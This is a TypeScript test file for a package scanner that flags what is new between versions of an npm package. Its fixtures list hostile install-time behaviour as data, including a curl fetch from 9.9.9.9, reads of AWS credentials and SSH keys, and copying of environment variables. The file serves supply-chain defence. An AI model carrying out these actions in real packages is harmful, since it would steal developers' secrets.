import assert from 'node:assert/strict';
import { test } from 'node:test';
import type { EventType, Evidence, Phase, ScanReport, Verdict } from '@taste/shared';
import { whatIsNew, withNews } from './index.ts';

let ids = 0;
const line = (
  type: EventType,
  tag: string | null,
  target: string,
  more: Partial<Evidence> = {},
): Evidence => ({
  id: ++ids,
  stepId: 1,
  phase: tag?.endsWith(' on install') ? 'install' : 'usage',
  type,
  target,
  process: 'x',
  blocked: false,
  tag,
  note: 'n',
  ...more,
});
const tested = (evidence: Evidence[], install: Verdict = 'green', usage: Verdict = 'green') =>
  ({ evidence, installVerdict: install, usageVerdict: usage }) as ScanReport;
const news = (newer: Evidence[], older: Evidence[]) => whatIsNew(tested(newer), tested(older))?.news;

const script = (command = 'node install.js', owner = 'x') =>
  line('script', 'Runs a script on install', command, { process: owner });
const server = (tag: string, host: string) => line('network', tag, host);
const file = (tag: string, path: string) => line('file', tag, path);

test('a trusted package that was taken over shows itself by what is new', () => {
  const hacked = [
    script('node preinstall.js'),
    server('Contacts 9.9.9.9 on install', '9.9.9.9'),
    line('process', 'Starts curl on install', 'curl http://9.9.9.9/x'),
  ];
  const result = whatIsNew(tested(hacked), tested([]));
  assert.deepEqual(result?.news, [
    'Runs a script on install',
    'Contacts 9.9.9.9 on install',
    'Starts curl on install',
  ]);
  assert.deepEqual(
    result?.lines,
    hacked.map(({ id }) => id),
  );
});

test('an official library that always did the same has nothing new', () => {
  const does = (path: string) => [
    file('Opens AWS logins', path),
    line('env', 'Asks for AWS_ACCESS_KEY_ID and 1 more variable', 'AWS_ACCESS_KEY_ID'),
    line('env', 'Asks for AWS_ACCESS_KEY_ID and 1 more variable', 'AWS_SECRET_ACCESS_KEY'),
    script(),
    line('process', 'Runs shell commands', `sh -c "a; b" ${path}`),
    line('process', null, 'only noted'),
  ];
  assert.deepEqual(
    news(does('~/.aws/config'), does('~/.aws/credentials')),
    [],
    'the same place, another file',
  );
});

test('counts only what is new', () => {
  const all = 'Contacts a.io and 2 more servers';
  const newer = [server(all, 'a.io'), server(all, 'b.io'), server(all, 'c.io')];
  assert.deepEqual(news(newer, [server('Contacts a.io', 'a.io')]), ['Contacts b.io and 1 more server']);
  assert.deepEqual(news(newer, [server(all, 'a.io'), server(all, 'b.io')]), ['Contacts c.io']);
  const asks = 'Asks for A_TOKEN and 1 more variable on install';
  assert.deepEqual(
    news(
      [line('env', asks, 'A_TOKEN'), line('env', asks, 'B_TOKEN')],
      [line('env', 'Asks for A_TOKEN on install', 'A_TOKEN')],
    ),
    ['Asks for B_TOKEN on install'],
  );
  const everything = line('env', 'Copies every environment variable', 'every environment variable');
  assert.deepEqual(
    news([line('env', 'Asks for A_TOKEN', 'A_TOKEN')], [everything]),
    [],
    'it already took all',
  );
  assert.deepEqual(news([everything], []), ['Copies every environment variable']);
});

test('going further in the same place is new, going less far is not', () => {
  const looks = file('Looks for SSH keys', '~/.ssh');
  const opens = file('Opens SSH keys', '~/.ssh/id_rsa');
  const changes = file('Changes SSH keys', '~/.ssh/id_rsa');
  assert.deepEqual(news([opens], [looks]), ['Opens SSH keys']);
  assert.deepEqual(news([changes], [opens]), ['Changes SSH keys']);
  assert.deepEqual(news([looks], [opens]), []);
  assert.deepEqual(news([file('Opens SSH keys on install', '~/.ssh/id_rsa')], [opens]), [
    'Opens SSH keys on install',
  ]);
});

test('another script of the same package is new, the same one is not', () => {
  assert.deepEqual(news([script()], [script()]), []);
  assert.deepEqual(news([script('node telemetry.js')], [script()]), ['Runs a different script on install']);
  assert.deepEqual(news([script(), script('node y.js', 'other')], [script()]), ['Runs a script on install']);
});

test('says when only one part could be compared', () => {
  const newer = tested([script(), server('Contacts a.io', 'a.io')]);
  const noUse = whatIsNew(newer, tested([], 'green', 'not_tested'));
  assert.deepEqual([noUse?.news, noUse?.only], [['Runs a script on install'], 'install']);
  const noInstall = whatIsNew(newer, tested([], 'not_tested', 'green'));
  assert.deepEqual([noInstall?.news, noInstall?.only], [['Contacts a.io'], 'usage']);
  assert.equal(whatIsNew(newer, tested([], 'not_tested', 'not_tested')), null, 'everything would look new');
});

test('a new install script is a reason to ask, an old one is not', () => {
  const evidence = [script()];
  const green = {
    verdict: 'green',
    installVerdict: 'green',
    usageVerdict: 'green',
    summary: 'Nothing.',
  } as const;
  const judged = (lines: number[], result: Parameters<typeof withNews>[0] = green) =>
    withNews(result, { news: [], lines, only: null }, evidence);
  assert.deepEqual(judged([]), green);
  assert.deepEqual(judged([evidence[0]?.id ?? 0]), {
    verdict: 'yellow',
    installVerdict: 'yellow',
    usageVerdict: 'green',
    summary: 'Does this fit what the package is for? If not, do not install it.',
  });
  for (const verdict of ['red', 'not_tested'] as const) {
    const phase: Phase = 'install';
    const before = { ...green, verdict, [`${phase}Verdict`]: verdict };
    assert.equal(judged([evidence[0]?.id ?? 0], before).verdict, verdict, 'never made to look better');
  }
});
